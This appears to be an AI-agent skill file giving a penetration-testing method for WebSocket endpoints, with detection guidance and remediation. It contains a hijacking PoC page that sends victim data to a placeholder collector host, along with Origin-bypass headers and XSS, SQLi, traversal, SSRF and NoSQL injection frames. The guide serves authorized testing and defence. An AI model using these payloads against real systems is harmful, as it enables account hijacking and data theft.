---
name: godmode-websocket-security
description: "WebSocket (ws/wss) security testing for authorized engagements: handshake and authentication flaws, cross-site WebSocket hijacking (CSWSH) from missing Origin validation plus cookie-based auth, origin-validation bypass, message injection (XSS, SQLi, command injection, and other sinks delivered over WS frames), input tampering of real-time/chat/trading/notification channels, token-in-URL leakage, and lack of message-rate limiting. Covers the Upgrade handshake, Sec-WebSocket-* headers, and tooling (Burp WebSocket tooling / repeater, wsrepl, websocat, browser PoC pages). Load when testing any WebSocket endpoint, a real-time feature, or triaging a suspected CSWSH or WS message-injection flaw."
version: "1.2.0"
last_verified: "2026-12-25"
category: api
surface: "WebSocket (ws/wss) application"
severity: high
difficulty: advanced
triggers:
  - "websocket security"
  - "cross-site websocket hijacking"
  - "cswsh"
  - "websocket testing"
  - "ws message injection"
  - "origin validation websocket"
  - "real-time chat security"
  - "sec-websocket handshake"
  - "websocket xss"
tags:
  - websocket
  - cswsh
  - origin-validation
  - real-time
  - message-injection
mitre:
  - T1190
  - T1557
cwe:
  - CWE-1385
  - CWE-352
  - CWE-346
  - CWE-79
  - CWE-89
owasp:
  - "WSTG-CLNT-10"
  - "A01:2025"
  - "A07:2025"
  - "API2:2023"
  - "API8:2023"
capec:
  - CAPEC-62
  - CAPEC-384
tools:
  - burp-suite
  - wsrepl
  - websocat
  - interactsh
prerequisites:
  - godmode-rules-of-engagement
related:
  - godmode-api-security
  - godmode-xss
  - godmode-sqli
  - godmode-jwt
authorization: required
sources:
  - title: "PortSwigger Web Security Academy — Testing for WebSockets vulnerabilities"
    url: "https://portswigger.net/web-security/websockets"
    kind: docs
  - title: "PortSwigger — Cross-site WebSocket hijacking (CSWSH)"
    url: "https://portswigger.net/web-security/websockets/cross-site-websocket-hijacking"
    kind: docs
  - title: "OWASP WSTG — Testing WebSockets (WSTG-CLNT-10)"
    url: "https://owasp.org/www-project-web-security-testing-guide/latest/4-Web_Application_Security_Testing/11-Client-side_Testing/10-Testing_WebSockets"
    kind: standard
  - title: "OWASP — WebSocket Security Cheat Sheet"
    url: "https://cheatsheetseries.owasp.org/cheatsheets/WebSocket_Security_Cheat_Sheet.html"
    kind: standard
  - title: "MITRE CWE-1385 — Missing Origin Validation in WebSockets"
    url: "https://cwe.mitre.org/data/definitions/1385.html"
    kind: standard
  - title: "Doyensec — wsrepl (WebSocket REPL for pentesting)"
    url: "https://github.com/doyensec/wsrepl"
    kind: tool
  - title: "HackTricks — WebSocket Attacks"
    url: "https://book.hacktricks.xyz/pentesting-web/websocket-attacks"
    kind: research
  - title: "RFC 6455 — The WebSocket Protocol"
    url: "https://datatracker.ietf.org/doc/html/rfc6455"
    kind: standard
  - title: "Next.js advisory GHSA-jcc7-9wpm-mj36 — null origin bypasses dev HMR WebSocket CSRF checks (CVE-2026-27977)"
    url: "https://github.com/vercel/next.js/security/advisories/GHSA-jcc7-9wpm-mj36"
    date: "2026"
    kind: advisory
  - title: "NVD — CVE-2026-27977 (Next.js missing origin validation in WebSockets)"
    url: "https://nvd.nist.gov/vuln/detail/CVE-2026-27977"
    date: "2026"
    kind: cve
  - title: "webpack-dev-server advisory GHSA-9jgg-88mc-972h — IP-address Origin headers always allowed, CSWSH source theft (CVE-2025-30360, fixed 5.2.1)"
    url: "https://github.com/webpack/webpack-dev-server/security/advisories/GHSA-9jgg-88mc-972h"
    date: "2025-06-03"
    kind: advisory
  - title: "Vitest advisory GHSA-9crc-q9x8-hgqq — CSWSH to RCE on the Vitest API server (CVE-2025-24964)"
    url: "https://github.com/vitest-dev/vitest/security/advisories/GHSA-9crc-q9x8-hgqq"
    date: "2025-02-04"
    kind: advisory
  - title: "CVE-2025-24010 — Vite dev server: no Origin validation on WebSocket connections"
    url: "https://www.cve.org/CVERecord?id=CVE-2025-24010"
    date: "2025-01-20"
    kind: cve
  - title: "PortSwigger — Single-packet attack / HTTP desync context for upgrade smuggling"
    url: "https://portswigger.net/research/smashing-the-state-machine"
    date: "2023-08"
    kind: research
---

# WebSocket Security — Offensive Testing Methodology

WebSockets upgrade an HTTP connection into a persistent, bidirectional channel (RFC 6455). That shift breaks two assumptions testers carry over from HTTP: (1) the *handshake* is an ordinary HTTP request that browsers send with the victim's cookies and **no CSRF protection by default**, which enables Cross-Site WebSocket Hijacking (CSWSH); and (2) once open, frames are often parsed into the same sinks as HTTP bodies (DB queries, DOM, shell, template engines) but with far less inspection — so classic injection rides over WS where a WAF never sees it. The key questions are always: *how is the connection authorized, is the Origin validated, and what does each message reach?*

> **Authorization:** Only test WebSocket endpoints within a written, authorized scope. CSWSH PoCs exfiltrate a real session's data and message injection can affect other connected users (chat, trading, notifications) — use planted test accounts and canary data, host PoC pages privately, and never target live users. See `godmode-rules-of-engagement`.

## Quick Workflow

1. **Find the endpoint** — spot `ws://`/`wss://` in JS, the `Upgrade: websocket` handshake in proxy history, and `new WebSocket(...)` calls.
2. **Analyze the handshake** — how is auth carried (cookie? token in URL? first-message auth?) and is `Origin` checked?
3. **CSWSH test** — can a cross-origin page open the socket with the victim's ambient credentials and read/send messages?
4. **Message analysis** — map every message type and where its fields land server-side (DB, broadcast, command, render).
5. **Inject** — XSS/SQLi/command/path payloads over frames; tamper identifiers for authz bugs.
6. **Rate/flow** — message flooding, missing per-message authz, replay.
7. **Prove impact safely**, write up (`godmode-reporting`).

---

## Reconnaissance & Surface Mapping

### Find and capture the handshake

```javascript
// In client JS, look for:
new WebSocket("wss://api.target.tld/ws?token=eyJ...")   // token in URL (leak-prone)
new WebSocket("wss://chat.target.tld/socket")           // cookie-auth (CSWSH candidate)
// socket.io / SockJS wrap WS: /socket.io/?EIO=4&transport=websocket
```

A WebSocket starts life as this HTTP request — capture it in Burp (it shows in the WebSockets history once upgraded):

```http
GET /ws HTTP/1.1
Host: api.target.tld
Upgrade: websocket
Connection: Upgrade
Sec-WebSocket-Key: dGhlIHNhbXBsZSBub25jZQ==
Sec-WebSocket-Version: 13
Origin: https://app.target.tld
Cookie: session=<victim session>
```

Note **exactly how the server authorizes the connection**:
- **Cookie only** (no CSRF token in the handshake, no Origin check) → prime CSWSH target.
- **Token in query string** → leaks via logs/referrer/history; test reuse and scope.
- **First-message auth** (`{"type":"auth","token":"..."}` after connect) → test whether other message types work *before* auth.

### Enumerate message types

Connect and observe, then catalog each message schema and its effect.

```bash
# websocat: raw interactive client
websocat "wss://api.target.tld/ws" -H "Cookie: session=$SESS"
# wsrepl (Doyensec): interactive REPL, can bootstrap from a Burp upgrade request, scriptable
wsrepl -u "wss://api.target.tld/ws" -t "$TOKEN"
```

---

## Detection & Triage

### Is the handshake CSRF-protected?

```http
# Replay the handshake with a forged Origin — does it still upgrade (101)?
GET /ws HTTP/1.1
Host: api.target.tld
Upgrade: websocket
Connection: Upgrade
Sec-WebSocket-Key: dGhlIHNhbXBsZSBub25jZQ==
Sec-WebSocket-Version: 13
Origin: https://evil.attacker.tld          <-- attacker-controlled
Cookie: session=<victim session>
```

Decision tree:
- **101 Switching Protocols with a wrong/absent/arbitrary Origin + cookie auth + no per-handshake CSRF token** → **CSWSH confirmed** (proceed to PoC).
- **Upgrade rejected on bad Origin** → test Origin-validation bypasses (below).
- **Auth is a CSRF-unpredictable token in the handshake (not just cookies)** → CSWSH mitigated; focus on message injection/authz instead.

### Origin-validation bypasses

If the server checks `Origin`, test for weak logic (same patterns as CORS):

```text
Origin: https://app.target.tld.evil.tld      # suffix not anchored
Origin: https://evil-app.target.tld          # substring/contains match
Origin: https://apptarget.tld                # missing dot / loose regex
Origin: null                                  # sandboxed iframe / data: / redirects
Origin: http://app.target.tld                 # scheme downgrade accepted?
(no Origin header)                            # non-browser clients; server defaults to allow?
```

A validation that uses `startsWith`, `contains`, or an unanchored regex is bypassable — craft an origin that satisfies the flawed check but you control.

---

## Exploitation

### Cross-Site WebSocket Hijacking (CSWSH)

Because the browser attaches the victim's cookies to the handshake and the server doesn't verify the request's origin, an attacker page can open an authenticated socket in the victim's context — and, unlike CSRF, **read responses** (full bidirectional access).

```html
<!-- Attacker-hosted PoC (serve privately, test only your planted victim account) -->
<script>
  // Victim visits this page while logged into target in the same browser.
  var ws = new WebSocket("wss://api.target.tld/ws");   // cookies auto-attached
  ws.onopen = function () {
    // Send whatever the app expects to pull sensitive data / perform actions
    ws.send(JSON.stringify({ type: "getMessages" }));
    ws.send(JSON.stringify({ type: "getProfile" }));
  };
  ws.onmessage = function (e) {
    // Exfiltrate the victim's data to the attacker (demonstration endpoint you control)
    fetch("https://<id>.oast.site/leak?d=" + encodeURIComponent(e.data), { mode: "no-cors" });
  };
</script>
```

Decision tree for impact:
- **Read-only messages return data** → information disclosure (chat history, PII, balances).
- **Action messages succeed** (send message as victim, change settings, place trade) → state-changing CSWSH, often account takeover-adjacent.
- Combine with weak per-message authz (below) to reach other users' objects.

Impact depends entirely on what the socket's message set exposes — enumerate it fully before writing severity.

### Message injection (frames → sinks)

Treat each frame field as an untrusted input into whatever the server does with it. WAFs usually inspect the HTTP body, not WS frames — injections that are blocked over REST frequently succeed over WS.

```json
// Stored/reflected XSS: message broadcast to other clients and rendered as HTML
{"type":"chat","room":"lobby","text":"<img src=x onerror=alert(document.domain)>"}
// SQLi over WS: a field that reaches a query
{"type":"search","q":"test' UNION SELECT username,password FROM users-- -"}
// Command / path / SSRF sinks reached via WS fields
{"type":"export","path":"../../etc/passwd"}
{"type":"fetch","url":"http://169.254.169.254/latest/meta-data/"}
// NoSQL operator injection
{"type":"login","user":"admin","pass":{"$ne":null}}
```

Decision tree: XSS fires in *other* connected clients → stored XSS with real-time delivery (high impact in chat/support apps). A WS field reaching SQL → treat as a normal SQLi sink (`godmode-sqli`); confirm with boolean/timing since errors may be swallowed. URL/path fields → `godmode-ssrf`. Use OAST to confirm blind sinks.

### Authentication & authorization flaws

```json
// 1. Send privileged/other-user actions before or without authenticating
{"type":"getMessages","userId":"<other user id>"}       // missing per-message authz (BOLA over WS)
{"type":"admin:broadcast","text":"x"}                    // function-level authz over WS (BFLA)
// 2. Token-in-URL reuse: the wss URL token is logged/shareable — replay it
// 3. First-message auth gap: issue data/action messages before the auth message
```

Many apps authorize only at connect time and then trust every subsequent frame — so a low-priv (or pre-auth) connection can request objects/functions it shouldn't. Test identifier swapping and privileged message types exactly like REST BOLA/BFLA (`godmode-api-security`).

### Rate / flooding

```text
# No per-message rate limit → flood broadcast channels, exhaust server memory,
# or brute OTP/login over WS (frames bypass HTTP rate limiters). Cap volume (OPSEC).
```

---

## Current Techniques & Recent CVEs

Keep dated and sourced; verify CVE numbers against the vendor advisory before reporting.

| Date | Technique / CVE | Applies to | Notes / Source |
|---|---|---|---|
| 2026 | **CVE-2026-27977 (Next.js)** — in `next dev`, an `Origin: null` request bypassed the HMR WebSocket CSRF/origin check even with `allowedDevOrigins` set; sandboxed/opaque contexts could connect. Affected 16.0.1–16.1.6, fixed **16.1.7** (GHSA-jcc7-9wpm-mj36). The canonical "`null` origin as an allowlist hole" case | Next.js dev servers on untrusted networks | cvelistV5 record + GHSA-jcc7-9wpm-mj36 (checked 2026-12-31) |
| 2025-06 | **CVE-2025-30360 (webpack-dev-server)** — the Origin check added for CVE-2018-14732 always allowed IP-address `Origin` headers, so a page served from an IP could open the dev WebSocket and steal source on non-Chromium browsers (CVSS 6.5) | webpack-dev-server < 5.2.1 | GHSA-9jgg-88mc-972h (cvelistV5) |
| 2025-01 | **CVE-2025-24010 (Vite)** — no Origin validation on the dev server's WebSocket plus permissive default CORS let any site send requests and read responses | Vite < 4.5.6, 5.0.0 to < 5.4.12, 6.0.0 to < 6.0.9 | cvelistV5 record |
| 2025-02 | **CVE-2025-24964 (Vitest)** — the `api` WebSocket server (enabled by Vitest UI) checked no Origin and had no auth → CSWSH → **RCE** | Vitest < 1.6.1, 2.0.0 to < 2.1.9, 3.0.0 to < 3.0.5 | GHSA-9crc-q9x8-hgqq (cvelistV5) |
| 2025–26 | **Unconditional `CheckOrigin`/early-return bypasses** — WS upgraders returning `true` for any origin or short-circuiting the check (MeshCentral 1.1.21 CVE-2026-66420: unconditional early return in `CheckWebServerOriginName()` with self-signed certs; Mailpit < 1.28.2 CVE-2026-22689: any origin accepted; Traccar ≤ 6.11.1 `/api/socket` CVE-2025-68930: no Origin check). Grep server code for `CheckOrigin: func(...) bool { return true }` | gorilla/websocket & similar servers | cvelistV5 records (checked 2026-12-31) |
| ongoing | **CSWSH via missing Origin validation + cookie auth** (CWE-1385) | cookie-auth WS without per-handshake CSRF token | PortSwigger CSWSH; MITRE CWE-1385 |
| ongoing | **SameSite as the modern mitigation** — `SameSite=Lax/Strict` on the session cookie breaks most CSWSH; `SameSite=None` (or token-not-cookie auth being absent) re-opens it | browser-delivered handshakes | OWASP WebSocket Cheat Sheet |
| ongoing | **WAF-blind message injection** — XSS/SQLi/command payloads over WS frames bypass HTTP-body WAFs | apps parsing WS frames into sinks | HackTricks WebSocket Attacks |
| ongoing | **Per-message authz gaps** — auth only at connect, frames trusted after → BOLA/BFLA over WS | real-time apps | OWASP WSTG-CLNT-10 |
| ongoing | **wsrepl automation** — scriptable WS fuzzing/replay bootstrapped from a Burp upgrade request | any ws/wss | Doyensec wsrepl |

---

## Payload Arsenal

The curated handshakes/frames above cover the common path. The **full arsenal** — the complete Origin-bypass matrix (suffix/substring/`null`/scheme/missing/IP-literal), socket.io/SockJS/STOMP/GraphQL-over-WS framing, per-field injection sets (XSS/SQLi/NoSQL/command/path/SSRF over frames), auth-over-WS and per-message BOLA/BFLA recipes, the ready-to-serve CSWSH PoC page, and websocat/wsrepl command snippets — is in [`arsenal.md`](arsenal.md) in this skill folder.

High-signal inline picks:

```http
# Forged-Origin handshake (the CSWSH test): 101 + arbitrary Origin + cookie = confirmed
GET /ws HTTP/1.1
Host: api.target.tld
Upgrade: websocket
Connection: Upgrade
Sec-WebSocket-Key: dGhlIHNhbXBsZSBub25jZQ==
Sec-WebSocket-Version: 13
Origin: null                      # also try https://evil.tld and omit the header entirely
Cookie: session=<victim session>
```

```json
// per-field injection over frames (WAF usually never sees these)
{"type":"chat","text":"<img src=x onerror=alert(document.domain)>"}
{"type":"search","q":"test' UNION SELECT username,password FROM users-- -"}
{"type":"login","user":"admin","pass":{"$ne":null}}
{"type":"export","path":"../../../../etc/passwd"}
{"type":"fetch","url":"http://169.254.169.254/latest/meta-data/"}
// authz over WS — other user's object / admin function from a low-priv or pre-auth socket
{"type":"getMessages","userId":"<other user id>"}      {"type":"admin:broadcast","text":"x"}
```

## WAF / Filter / Defense Bypass

- **Channel choice is the bypass**: payloads blocked on REST often pass over WS because inline WAFs don't parse frames — always retry a blocked injection over the socket.
- **Origin check bypass**: unanchored/`contains`/`startsWith` validation, `null` origin via sandboxed iframe or `data:`/redirect chains, missing-Origin (non-browser) default-allow.
- **Encoding over frames**: the same encoding/mutation tricks from `godmode-waf-bypass` apply to frame contents when a message-level filter exists.

---

## Proving Impact (Safe PoC)

- **CSWSH**: host the PoC page **privately**, trigger it only with your **own planted victim account**, and exfiltrate a **canary value** you planted (not real user data) to an **OAST/collector you control**. Screenshot: the forged-Origin 101 handshake, the attacker page, and the leaked canary.
- **Message injection**: prove XSS with `alert(document.domain)` or a DOM marker delivered to a *second test client you control*; for SQLi use a safe read (`version()`); for SSRF use OAST or a non-sensitive internal endpoint. No destructive writes.
- **Authz**: use two planted accounts and a canary object; show the low-priv/other-user socket reaching it.
- Cap flooding tests to a short burst; never degrade the service for real users.

## Detection / Defender View

- **In logs/telemetry**: WebSocket `101` upgrades whose `Origin` doesn't match an allowlisted app origin, or handshakes with absent/`null`/mismatched Origin carrying a valid session cookie (CSWSH); frames containing HTML/script/SQL metacharacters; a single connection issuing privileged or other-user message types; one socket emitting an abnormal message volume (flood/brute); tokens appearing in WS URLs within access logs.
- **Signatures/queries**: compare handshake `Origin` against the server allowlist and alert on mismatch; apply content inspection to decoded frame payloads (XSS/SQLi patterns), not just HTTP bodies; enforce and log per-message authorization decisions; rate-count messages per connection and per account.
- **Hunt**: sessions whose socket is opened from an unexpected `Referer`/origin; chat/notification content rendering as markup to other users; WS endpoints reachable before the auth message; cookies set `SameSite=None` on real-time apps.

## Remediation

- **Validate `Origin` server-side** against a strict allowlist on every handshake (anchored exact match, not `contains`/`startsWith`). (CWE-1385)
- **CSRF-protect the handshake** — require an unpredictable, per-session token in the handshake (query/subprotocol/first message) in addition to cookies; do not rely on cookies alone. (CWE-352)
- **`SameSite=Lax`/`Strict`** on session cookies so cross-site handshakes don't carry credentials.
- **Authorize every message**, not just the connection — re-check object ownership and function permission per frame (prevents BOLA/BFLA over WS).
- **Treat all frame data as untrusted** — parameterize queries, output-encode broadcast content, validate/allowlist URLs and paths (XSS/SQLi/SSRF/traversal). (CWE-79/89)
- **Don't put tokens in the WS URL**; use short-lived, scoped tokens delivered in the handshake body/subprotocol.
- **Rate-limit messages** per connection and per account; cap frame/message size; use `wss://` (TLS) exclusively.

## Engagement Cheatsheet

```bash
# 1. find ws/wss endpoints in JS + Burp WebSockets history; note how auth is carried
# 2. replay handshake with Origin: https://evil.tld (+ victim cookie) -> 101 == CSWSH
# 3. if Origin checked: try suffix/substring/null/missing-Origin bypasses
# 4. enumerate message types:  websocat wss://host/ws -H "Cookie: ..."   |  wsrepl -u wss://host/ws
# 5. inject per field: <img src=x onerror=alert()> , ' UNION SELECT.. , ../../etc/passwd , http://169.254.169.254/
# 6. authz: request other users'/admin message types from a low-priv/pre-auth socket
# 7. CSWSH PoC page -> planted victim -> exfil canary to OAST; screenshot the 101 + leak
```

## Pitfalls & OPSEC

- **CSWSH needs ambient auth**: it only works if the socket authorizes from cookies the browser auto-sends; token-in-handshake (non-cookie) auth defeats it — confirm the auth model first.
- **`SameSite` default**: modern browsers default cookies to `Lax`, which blocks many CSWSH PoCs — test with the app's actual cookie flags; `SameSite=None` is the vulnerable case.
- **Swallowed errors**: WS servers often return nothing on injection — use boolean/timing (SQLi) and OAST (blind SSRF/XSS) to confirm.
- **Stored XSS hits real users**: broadcast channels deliver your payload to everyone connected — use a benign marker and a second *test* client, never live users.
- **Reconnect/keepalive noise**: sockets auto-reconnect and send heartbeats; filter these when analyzing to avoid false "activity."
- **Flooding = DoS**: message floods can take down the channel — short bursts only, coordinate with the client.

## Key References

- CWE-1385 (missing origin validation in WebSockets), CWE-352 (CSRF), CWE-346 (origin validation error), CWE-79 (XSS), CWE-89 (SQLi); OWASP WSTG-CLNT-10, A01:2025, A07:2025, API2:2023, API8:2023; CAPEC-62 (CSRF), CAPEC-384; ATT&CK T1190, T1557.
- PortSwigger — Testing for WebSockets vulnerabilities & CSWSH — https://portswigger.net/web-security/websockets and https://portswigger.net/web-security/websockets/cross-site-websocket-hijacking
- OWASP WSTG — Testing WebSockets (WSTG-CLNT-10) — https://owasp.org/www-project-web-security-testing-guide/
- OWASP — WebSocket Security Cheat Sheet — https://cheatsheetseries.owasp.org/cheatsheets/WebSocket_Security_Cheat_Sheet.html
- MITRE CWE-1385 — https://cwe.mitre.org/data/definitions/1385.html
- Doyensec — wsrepl — https://github.com/doyensec/wsrepl
- HackTricks — WebSocket Attacks — https://book.hacktricks.xyz/pentesting-web/websocket-attacks
- RFC 6455 — The WebSocket Protocol — https://datatracker.ietf.org/doc/html/rfc6455
- Dev-server CSWSH advisories — Next.js GHSA-jcc7-9wpm-mj36 (CVE-2026-27977), webpack-dev-server GHSA-9jgg-88mc-972h (CVE-2025-30360), Vitest GHSA-9crc-q9x8-hgqq (CVE-2025-24964); Vite CVE-2025-24010 — https://www.cve.org/CVERecord?id=CVE-2025-24010
